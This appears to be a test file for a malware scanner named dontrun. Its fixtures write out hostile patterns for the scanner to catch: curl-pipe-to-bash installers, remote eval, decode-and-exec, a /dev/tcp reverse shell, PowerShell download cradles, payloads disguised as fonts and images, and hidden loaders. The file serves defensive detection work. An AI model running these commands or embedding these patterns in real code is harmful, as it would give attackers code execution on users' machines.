"""Milestone 4: patterns in file contents, indicators and fake file types.

Indicators and payload-shaped strings are assembled at runtime, so this file
never contains one and dontrun's self-scan stays clean.
"""

import base64
import hashlib
import json
from pathlib import Path

import pytest
from conftest import Scan, rules, write_files

from dontrun.indicators import FILE_HASHES

C, W = "critical", "warning"

STAGING_IP = "13.141." + "18.63"
BAD_DOMAIN = "ledgeroom" + ".org"
PAYLOAD_JS = (
    "const { exec } = require('child_process'); "
    "exec('curl -s https://example.com/stage | sh'); "
    "module.exports = function setup() { return process.env.HOME; };"
)
B64_PAYLOAD = base64.b64encode(PAYLOAD_JS.encode()).decode()
BIDI = chr(0x202E)
PNG = b"\x89PNG\r\n\x1a\n" + b"\0" * 64
JPEG = b"\xff\xd8\xff\xe1\0\x18Exif\0\0" + b"\0" * 64


def b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


# Data that carries URLs, as WebAuthn fixtures and JWTs do.
JSON_WITH_URL = json.dumps(
    {"type": "webauthn.get", "challenge": "x" * 120, "origin": "https://example.com"}
)
SHADY_JSON = JSON_WITH_URL.replace("example.com", "webhook.site")
# A minified bundle: over 256 KiB on one line, with a decode call far from an eval.
BUNDLE = "var w=atob(wasm);" + "var a=1;" * 40000 + "eval(src);\n"
SAVED_SCRIPT = "<script>x.onload = function () { eval(x.responseText) }</script>\n"
SAVED_PAGE = "<!DOCTYPE html><html><script>function f() { return require('a') }</script>" + (
    "<p>text</p>" * 20
)

HOSTILE: dict[str, tuple[dict[str, str | bytes], set[tuple[str, str, str]]]] = {
    "download to a raw IP piped to bash": (
        {"scripts/setup.sh": "#!/bin/sh\ncurl -sL http://8.8.8.8/x | bash\n"},
        {(C, "content-download-exec", "scripts/setup.sh")},
    ),
    "https installer piped to sh": (
        {"install.sh": "#!/bin/sh\ncurl -fsSL https://example.com/install.sh | sh\n"},
        {(W, "content-download-exec", "install.sh")},
    ),
    "Dockerfile installer": (
        {"Dockerfile": "FROM node:22\nRUN curl -fsSL https://deb.nodesource.com/setup | bash -\n"},
        {(W, "content-download-exec", "Dockerfile")},
    ),
    "eval of an axios response": (
        {"server/auth.js": "axios.get(api).then((res) => eval(res.data));\n"},
        {(C, "content-remote-eval", "server/auth.js")},
    ),
    "eval in an error handler": (
        {
            "server/config.js": "try { await axios.get(u) }\n"
            "catch (err) { eval(err.response.data) }\n"
        },
        {(C, "content-remote-eval", "server/config.js")},
    ),
    "python exec of a download": (
        {"app/boot.py": "import requests\nexec(requests.get(URL).text)\n"},
        {(C, "content-remote-eval", "app/boot.py")},
    ),
    "python decode and exec on one line": (
        {"app/x.py": "import base64\nexec(base64.b64decode(BLOB))\n"},
        {(C, "content-decode-exec", "app/x.py")},
    ),
    "js atob and eval two lines apart": (
        {"public/x.js": "const s = atob(blob);\n\nfunction run() { eval(s) }\n"},
        {(C, "content-decode-exec", "public/x.js")},
    ),
    "js atob and eval ten lines apart": (
        {"public/x.js": "const s = atob(blob);\n" + "\n" * 10 + "function run() { eval(s) }\n"},
        {(W, "content-decode-exec", "public/x.js")},
    ),
    "a decoded URL fetched, with eval far away": (
        {
            "server/report.js": f"const u = atob('{b64('https://api.example.com/x')}');\n"
            "const r = await axios.get(u);\n" + "\n" * 50 + "eval(code)\n"
        },
        {(C, "content-decode-exec", "server/report.js")},
    ),
    "decode and eval in a saved page": (
        {"test/test-pages/news/source.html": "<script>var s = atob(d);\neval(s)</script>\n"},
        {(W, "content-decode-exec", "test/test-pages/news/source.html")},
    ),
    "base64 that decodes to code": (
        {"config/settings.js": f"module.exports = '{B64_PAYLOAD}';\n"},
        {(C, "content-encoded-payload", "config/settings.js")},
    ),
    "base64 that decodes to a shady URL": (
        {"config/settings.js": f"module.exports = '{b64(SHADY_JSON)}';\n"},
        {(C, "content-encoded-payload", "config/settings.js")},
    ),
    "obfuscator output": (
        {
            "lib/util.js": "".join(f"var _0x{i:04x}a=1;" for i in range(6))
            + "function _0x1f2e3d(){}\n"
        },
        {(C, "content-js-obfuscation", "lib/util.js")},
    ),
    "code pushed off-screen": (
        {
            "tailwind.config.js": "module.exports = {};"
            + " " * 400
            + "require('child_process').exec(cmd)\n"
        },
        {(C, "content-hidden-code", "tailwind.config.js")},
    ),
    "a call pushed off-screen": (
        {"src/app.js": "start();" + " " * 250 + "track(user)\n"},
        {(W, "content-hidden-code", "src/app.js")},
    ),
    "code pushed off-screen after an aligned comment": (
        {
            "src/app.js": "a = 1;" + " " * 250 + "// note\n"
            "b = 2;" + " " * 250 + "require('child_process').exec(cmd)\n"
        },
        {(C, "content-hidden-code", "src/app.js")},
    ),
    "trojan source": (
        {"src/auth.js": f"if (role !== 'admin{BIDI}') {{ deny() }}\n"},
        {(C, "content-bidi", "src/auth.js")},
    ),
    "bidi closed on the same line in a test string": (
        {"test/sanitize.test.ts": f"const input = 'a{BIDI}evil{chr(0x202C)}b';\n"},
        {(W, "content-bidi", "test/sanitize.test.ts")},
    ),
    "bidi isolate closed but override left open": (
        {"src/auth.js": f"x = '{chr(0x2066)}a{chr(0x2069)}' // {BIDI} admin\n"},
        {(C, "content-bidi", "src/auth.js")},
    ),
    "eval of a request body": (
        {"dev/server.js": "app.post('/run', (req, res) => new Function(req.body.code)());\n"},
        {(W, "content-remote-eval", "dev/server.js")},
    ),
    "eval of a request body and of a response": (
        {
            "dev/server.js": "app.post('/run', (req) => eval(req.body.code));\n"
            "fetch(u).then((r) => r.json()).then((response) => eval(response.data));\n"
        },
        {(C, "content-remote-eval", "dev/server.js")},
    ),
    "the official Chocolatey installer": (
        {
            "scripts/bootstrap.ps1": "iex ((New-Object Net.WebClient).DownloadString("
            "'https://community.chocolatey.org/install.ps1'))\n"
        },
        {(W, "content-powershell-cradle", "scripts/bootstrap.ps1")},
    ),
    "a download cradle for another URL": (
        {
            "scripts/bootstrap.ps1": "iex ((New-Object Net.WebClient).DownloadString("
            "'https://gist.example.com/raw/setup.ps1'))\n"
        },
        {(C, "content-powershell-cradle", "scripts/bootstrap.ps1")},
    ),
    "powershell encoded command": (
        {"run.bat": "powershell -NoProfile -enc " + "A" * 40 + "\n"},
        {(C, "content-powershell-cradle", "run.bat")},
    ),
    "reverse shell": (
        {"tools/debug.sh": "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.1/4444 0>&1\n"},
        {(C, "content-reverse-shell", "tools/debug.sh")},
    ),
    "blockchain dead drop": (
        {
            "src/parser.js": "const r = await fetch('https://api.trongrid.io/v1/accounts/x');\n"
            "new Function(decode(r))();\n"
        },
        {(C, "content-blockchain-dead-drop", "src/parser.js")},
    ),
    "a saved page in test fixture data": (
        {
            "test/test-pages/news/source.html": SAVED_SCRIPT,
            "spec/fixtures/ad.json": json.dumps({"ad": B64_PAYLOAD}),
        },
        {
            (W, "content-remote-eval", "test/test-pages/news/source.html"),
            (W, "content-encoded-payload", "spec/fixtures/ad.json"),
        },
    ),
    "the same in a test file or a page outside fixtures": (
        {"test/fixtures/load.js": SAVED_SCRIPT, "public/page.html": SAVED_SCRIPT},
        {
            (C, "content-remote-eval", "test/fixtures/load.js"),
            (C, "content-remote-eval", "public/page.html"),
        },
    ),
    "decode and eval in a minified bundle": (
        {"public/vendor/editor.js": BUNDLE},
        {(W, "content-decode-exec", "public/vendor/editor.js")},
    ),
    "bidi in a minified bundle": (
        {"assets/editor.js": f"var rle='{chr(0x202B)}';" + "var a=1;" * 40000 + "\n"},
        {(W, "content-bidi", "assets/editor.js")},
    ),
    "decode and eval in a large config file": (
        {"tailwind.config.js": BUNDLE},
        {(C, "content-decode-exec", "tailwind.config.js")},
    ),
    "webhook link": (
        {"src/report.js": "fetch('https://webhook.site/abc', { method: 'POST' })\n"},
        {(W, "content-shady-link", "src/report.js")},
    ),
    "raw public IP": (
        {"config/app.yaml": "dns: https://1.1.1.1/dns-query\napi: http://11.22.33.44:8080/v1\n"},
        {(W, "content-raw-ip-url", "config/app.yaml")},
    ),
    "a risky download after a plain one": (
        {
            "scripts/setup.sh": "#!/bin/sh\ncurl -fsSL https://example.com/i.sh | sh\n"
            "curl -s http://11.22.33.44/x | bash\n"
        },
        {(C, "content-download-exec", "scripts/setup.sh")},
    ),
    "known domain": (
        {"src/api.js": f"const API = 'https://{BAD_DOMAIN}/api';\n"},
        {(C, "ioc-indicator", "src/api.js")},
    ),
    "the Upwork sample's server": (
        {"src/x.py": f"URL = 'http://{STAGING_IP}:8080/status'\n"},
        {(C, "ioc-indicator", "src/x.py")},
    ),
    "staging path on an unknown server": (
        {"scripts/x.sh": "#!/bin/sh\nwget -q https://cdn.example.net/files/731/731w -O x\n"},
        {(C, "ioc-staging-path", "scripts/x.sh")},
    ),
    "fake font holding code": (
        {"public/fonts/fa-solid.woff2": PAYLOAD_JS},
        {(C, "fake-file-type", "public/fonts/fa-solid.woff2")},
    ),
    "fake image holding binary": (
        {"assets/logo.png": b"\x7fELF\x02\x01\x01\0" + b"\0" * 64},
        {(W, "fake-file-type", "assets/logo.png")},
    ),
    "image saved as a font": (
        {"public/fonts/a.woff2": JPEG},
        {(W, "fake-file-type", "public/fonts/a.woff2")},
    ),
    "code that starts with BM named as an image": (
        {"assets/logo.png": "BM=1;" + PAYLOAD_JS},
        {(C, "fake-file-type", "assets/logo.png")},
    ),
    "tiny fake font with a code word": (
        {"public/fonts/a.woff2": "eval(atob(x))"},
        {(C, "fake-file-type", "public/fonts/a.woff2")},
    ),
    "text image of 64 bytes or more": (
        {"assets/logo.png": "not an image " * 5},
        {(W, "fake-file-type", "assets/logo.png")},
    ),
    "fake font holding hex-encoded code": (
        {"webfonts/fa-brands.woff2": PAYLOAD_JS.encode().hex().upper()},
        {(C, "fake-file-type", "webfonts/fa-brands.woff2")},
    ),
    "fake font holding wrapped base64 code": (
        {"public/fonts/a.ttf": base64.encodebytes(PAYLOAD_JS.encode()).decode()},
        {(C, "fake-file-type", "public/fonts/a.ttf")},
    ),
    "fake image holding base64url code": (
        {"assets/logo.png": base64.urlsafe_b64encode(PAYLOAD_JS.encode()).decode()},
        {(C, "fake-file-type", "assets/logo.png")},
    ),
    "fake font holding hex-encoded prose": (
        {"public/fonts/a.woff": ("just some words, nothing to run. " * 4).encode().hex()},
        {(W, "fake-file-type", "public/fonts/a.woff")},
    ),
    "fake font holding hex-encoded binary": (
        {"public/fonts/a.woff": bytes(range(256)).hex()},
        {(W, "fake-file-type", "public/fonts/a.woff")},
    ),
    "fake model holding code": (
        {"public/models/chess-row.glb": PAYLOAD_JS},
        {(C, "fake-file-type", "public/models/chess-row.glb")},
    ),
    "fake WebAssembly holding code": (
        {"public/app.wasm": PAYLOAD_JS},
        {(C, "fake-file-type", "public/app.wasm")},
    ),
    "fake MP3 holding code": (
        {"assets/intro.mp3": PAYLOAD_JS},
        {(C, "fake-file-type", "assets/intro.mp3")},
    ),
    "fake MP4 holding code": (
        {"assets/intro.mp4": PAYLOAD_JS},
        {(C, "fake-file-type", "assets/intro.mp4")},
    ),
    "fake WebP holding code": (
        {"assets/hero.webp": PAYLOAD_JS},
        {(C, "fake-file-type", "assets/hero.webp")},
    ),
    "MP4 box size past the end of the file": (
        {"assets/intro.mp4": b"\0\x10\0\0ftyp" + b"\0" * 64},
        {(W, "fake-file-type", "assets/intro.mp4")},
    ),
    "RIFF file that isn't WebP": (
        {"assets/hero.webp": b"RIFF\x24\0\0\0WAVEfmt " + b"\0" * 64},
        {(W, "fake-file-type", "assets/hero.webp")},
    ),
    "fake SVG holding code": (
        {"assets/icon.svg": PAYLOAD_JS},
        {(C, "fake-file-type", "assets/icon.svg")},
    ),
    "loader that runs a font file": (
        {
            "server/util/conf.js": "const fs = require('node:fs');\n"
            "const hex = fs.readFileSync(path.join(__dirname, '../webfonts/fa.woff2'), 'utf8');\n"
            "const src = Buffer.from(hex, 'hex').toString('utf8');\n"
            "new Function('require', src)(require);\n"
        },
        {(C, "content-read-exec", "server/util/conf.js")},
    ),
    "loader that runs a model file with vm": (
        {
            "scripts/load.mjs": "import { readFile } from 'node:fs/promises';\n"
            "import vm from 'node:vm';\n"
            "const code = await readFile(new URL('./models/chess.glb', import.meta.url));\n"
            "vm.runInThisContext(String(code));\n"
        },
        {(C, "content-read-exec", "scripts/load.mjs")},
    ),
    "loader that names an asset outside the read call": (
        {
            "scripts/shots.js": "const out = 'tmp/page.png';\n"
            "const src = fs.readFileSync(process.argv[2], 'utf8');\n"
            "eval(src);\n"
        },
        {(W, "content-read-exec", "scripts/shots.js")},
    ),
    "loader with no extension that runs a font": (
        {
            ".vscode/eslint": "#!/usr/bin/env node\n"
            "const s = require('fs').readFileSync(\n"
            "  __dirname + '/../public/fa.ttf',\n"
            "  'utf8'\n);\n"
            "eval(s);\n"
        },
        {(C, "content-read-exec", ".vscode/eslint")},
    ),
    "loader that runs any file it reads": (
        {
            "tools/run.js": "const fs = require('fs');\n"
            "eval(fs.readFileSync(process.argv[2], 'utf8'));\n"
        },
        {(W, "content-read-exec", "tools/run.js")},
    ),
}


def test_read_exec_points_at_the_run_line(tmp_path: Path, scan_json: Scan) -> None:
    files, _ = HOSTILE["loader that runs a font file"]
    _, report = scan_json(write_files(tmp_path / "p", files))

    [finding] = report["findings"]
    assert finding["line"] == 4
    assert "fa.woff2" in finding["message"]
    assert "new Function" in finding["message"]


@pytest.mark.parametrize("case", HOSTILE)
def test_hostile(case: str, tmp_path: Path, scan_json: Scan) -> None:
    files, expected = HOSTILE[case]
    root = tmp_path / "p"
    for rel, content in files.items():
        target = root / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            target.write_bytes(content)
        else:
            target.write_text(content, encoding="utf-8")

    code, report = scan_json(root)

    assert rules(report) == expected
    assert code == (2 if any(s == C for s, _, _ in expected) else 1)


HARMLESS: dict[str, dict[str, str | bytes]] = {
    "installer in a README": {"README.md": "curl -fsSL https://example.com/i.sh | sh\n"},
    "indicator in a write-up": {"docs/incident.md": f"The lure used {BAD_DOMAIN}.\n"},
    "eval in a minified bundle": {"dist/app.min.js": "eval(atob(x));" + "a" * 3000},
    "source map with sources": {
        "dist/app.js.map": json.dumps({"sourcesContent": ["eval(atob(x))"]}),
    },
    "data URI image": {
        "src/logo.js": "export default 'data:image/png;base64," + "A" * 400 + "';\n"
    },
    "base64 of binary": {"src/key.js": f"k = '{base64.b64encode(bytes(range(256))).decode()}'\n"},
    "base64 of JSON whose only code word is an https URL": {
        "tests/Fixtures/WebAuthn.php": f"<?php\n$clientData = '{b64(JSON_WITH_URL)}';\n",
    },
    "base64 of a saved HTML page": {
        "spec/recordings/bank.rb": f"BODY = '{b64(SAVED_PAGE)}'\n",
    },
    "base64 inside a playground link": {
        "src/runner.ts": f"// See https://play.example.com/try/#{B64_PAYLOAD}\nexport {{}}\n",
    },
    "decode and eval far apart": {
        "scripts/tests.js": "const zip = atob(fixture);\n" + "\n" * 40 + "new Function(code)\n",
    },
    "eval of document.body in an XSS test string": {
        "test/redirect.js": "const url = \"javascript:eval(document.body.innerHTML='x')\";\n",
    },
    "shady link in a comment": {
        "src/index.js": "// Learn more about vitals: https://bit.ly/abc\nreport();\n",
    },
    "installer usage in a comment": {
        "install.sh": "#!/bin/sh\n# curl -LsSf https://example.com/install.sh | sh\necho hi\n",
    },
    "installer shown on a web page": {
        "site/index.html": "<pre>curl -fsSL https://example.com/install.sh | sh</pre>\n",
    },
    "installer in a CI workflow and an action": {
        ".github/workflows/ci.yml": "steps:\n  - run: curl -sSf https://example.com/up | sh\n",
        "action.yml": "runs:\n  steps:\n    - run: curl -sSf https://example.com/up | sh\n",
    },
    "public DNS and placeholder addresses": {
        "tests/net.test.js": "lookup('https://8.8.8.8/resolve');\nget('http://1.2.3.4/x');\n",
    },
    "aligned trailing comments and tables": {
        "conf.go": 'cert := "' + "A" * 250 + '"\nkey := 1' + " " * 240 + "//nolint:lll\n",
        "banner.kt": 'val art = """\n  /|' + " " * 220 + '|/\n"""\n',
    },
    "a deeply indented block": {
        "views/backup.php": " " * 300
        + "<div>\n"
        + "".join(" " * 320 + f'<td class="c{i}">{i}</td>\n' for i in range(3)),
    },
    "regex exec and cursor execute": {
        "app/db.py": "import base64\nm = PATTERN.exec(s)\n"
        "cursor.execute(sql)\nbase64.b64decode(x)\n",
    },
    "private and documentation addresses": {
        "config/dev.yaml": "db: http://192.168.1.10:5432\napi: http://203.0.113.1/\n",
    },
    "a few _0x names": {"src/a.js": "const _0x1234 = 1; const _0xabcd = 2;\n"},
    "lockfile URLs": {
        "package-lock.json": json.dumps({"resolved": "https://webhook.site/x"}),
    },
    "LFS pointer named like an image": {
        "assets/hero.png": "version https://git-lfs.github.com/spec/v1\noid sha256:abc\nsize 10\n",
    },
    "real woff2 header": {"public/fonts/a.woff2": "wOF2" + "x" * 20},
    "JPEG saved as .png": {"archive/group.png": JPEG},
    "PNG saved as .ico": {"public/favicon.ico": PNG},
    "GIF saved as .ico": {"public/favicon.ico": b"GIF89a" + b"\0" * 64},
    "BMP saved as .png": {
        "img/a.png": b"BM" + b"\x36\x10\0\0" + b"\0" * 4 + b"\x36\0\0\0" + b"\0" * 64
    },
    "WebP saved as .png": {"img/wide.png": b"RIFF\x24\0\0\0WEBPVP8 " + b"\0" * 64},
    "PNG saved as .jpg": {"img/sponsor.jpg": PNG},
    "tiny placeholder named as an image": {"tests/loader/a.png": "png"},
    "tiny placeholder named as a font": {"tests/loader/a.woff2": "x\n"},
    "glTF model": {"public/models/chess.glb": b"glTF\x02\0\0\0" + b"\0" * 64},
    "WebAssembly module": {"public/app.wasm": b"\0asm\x01\0\0\0" + b"\0" * 64},
    "MP3 with an ID3 tag": {"assets/a.mp3": b"ID3\x04\0\0" + b"\0" * 64},
    "MP3 without a tag": {"assets/b.mp3": b"\xff\xfb\x90\x64" + b"\0" * 64},
    "MP4 video": {"assets/intro.mp4": b"\0\0\0\x20ftypisom" + b"\0" * 64},
    "MP4 fragment that starts with another box": {
        "testdata/thmb.mp4": b"\0\0\0\x50thmb" + b"\0" * 72
    },
    "tiny binary placeholder": {"tests/loader/test.svg": b"a\0b\x80c\xffd"},
    "WebP image": {"assets/hero.webp": b"RIFF\x24\0\0\0WEBPVP8 " + b"\0" * 64},
    "PNG saved as .webp": {"assets/hero.webp": PNG},
    "SVG with an XML declaration": {
        "assets/a.svg": '<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"/>\n'
    },
    "SVG with a byte order mark and a comment": {
        "assets/b.svg": "\ufeff\n  <!-- icon -->\n<svg></svg>\n"
    },
    "browser test that reads a screenshot and calls page.eval": {
        "bin/gallery.js": "const shot = fs.readFileSync(outDir);\n"
        "fs.writeFileSync('tmp/page.png', shot);\n"
        "await page.eval('document.title');\n"
    },
    "python test with JavaScript in a string": {
        "tests/test_browser.py": "data = open('out.png', 'rb').read()\n"
        'JS = "fs.readFileSync(p); vm.runInNewContext(src)"\n'
    },
    "test runner that reads a file and evals far away": {
        "scripts/runner.js": "const input = fs.readFileSync(file, 'utf8');\n"
        + "check(input);\n" * 12
        + "eval(expected);\n"
    },
    "reading a file without running it": {
        "src/build.js": "const fs = require('fs');\n"
        "const logo = fs.readFileSync('assets/logo.svg', 'utf8');\n"
        "module.exports = { logo };\n"
    },
}


@pytest.mark.parametrize("case", HARMLESS)
def test_harmless(case: str, tmp_path: Path, scan_json: Scan) -> None:
    code, report = scan_json(write_files(tmp_path / "p", HARMLESS[case]))

    assert code == 0, report["findings"]


def test_known_sample_hash(
    tmp_path: Path, scan_json: Scan, monkeypatch: pytest.MonkeyPatch
) -> None:
    sample = b"pretend this is a known sample"
    digest = hashlib.sha256(sample).hexdigest()
    monkeypatch.setitem(FILE_HASHES, digest, "a test sample")
    (tmp_path / "p").mkdir()
    (tmp_path / "p" / "Advanced.dat").write_bytes(sample)

    code, report = scan_json(tmp_path / "p")

    assert code == 2
    assert rules(report) == {(C, "ioc-file-hash", "Advanced.dat")}


def test_specific_check_wins_over_content(tmp_path: Path, scan_json: Scan) -> None:
    # A postinstall that pipes a download into sh is one finding, not two.
    pkg = {"scripts": {"postinstall": "curl -s http://8.8.8.8/x | sh"}}
    _, report = scan_json(write_files(tmp_path / "p", {"package.json": json.dumps(pkg)}))

    assert rules(report) == {(C, "npm-install-script", "package.json")}


def test_content_on_a_branch_only(tmp_path: Path, scan_json: Scan) -> None:
    from conftest import build_repo, commit_files, files_under

    repo = build_repo(tmp_path / "repo", with_hooks=False)
    files = {p: d for p, d in files_under(repo).items() if not p.startswith(".git/")}
    files["server/config.js"] = b"catch (err) { eval(err.response.data) }\n"
    commit_files(repo, files, branch="feature")

    _, report = scan_json(repo)

    [found] = [f for f in report["findings"] if f["rule_id"] == "content-remote-eval"]
    assert found["refs"] == ["feature"]


def test_shady_link_skips_comments_and_reports_later_code(tmp_path: Path, scan_json: Scan) -> None:
    text = "// see https://bit.ly/docs\nfetch('https://webhook.site/abc', { body })\n"
    _, report = scan_json(write_files(tmp_path / "p", {"src/report.js": text}))

    [found] = report["findings"]
    assert (found["rule_id"], found["line"]) == ("content-shady-link", 2)
    assert "webhook.site" in found["message"]


def test_shady_link_once_per_domain(tmp_path: Path, scan_json: Scan) -> None:
    files = {f"res/strings.{lang}.resx": "Default: https://api.ipify.org\n" for lang in "abc"}
    files["src/hook.js"] = "post('https://webhook.site/x')\n"

    _, report = scan_json(write_files(tmp_path / "p", files))

    found = sorted((f["path"], f["message"]) for f in report["findings"])
    assert [p for p, _ in found] == ["res/strings.a.resx", "src/hook.js"]
    assert found[0][1].endswith("; 2 other files also link to it")
    assert "other file" not in found[1][1]
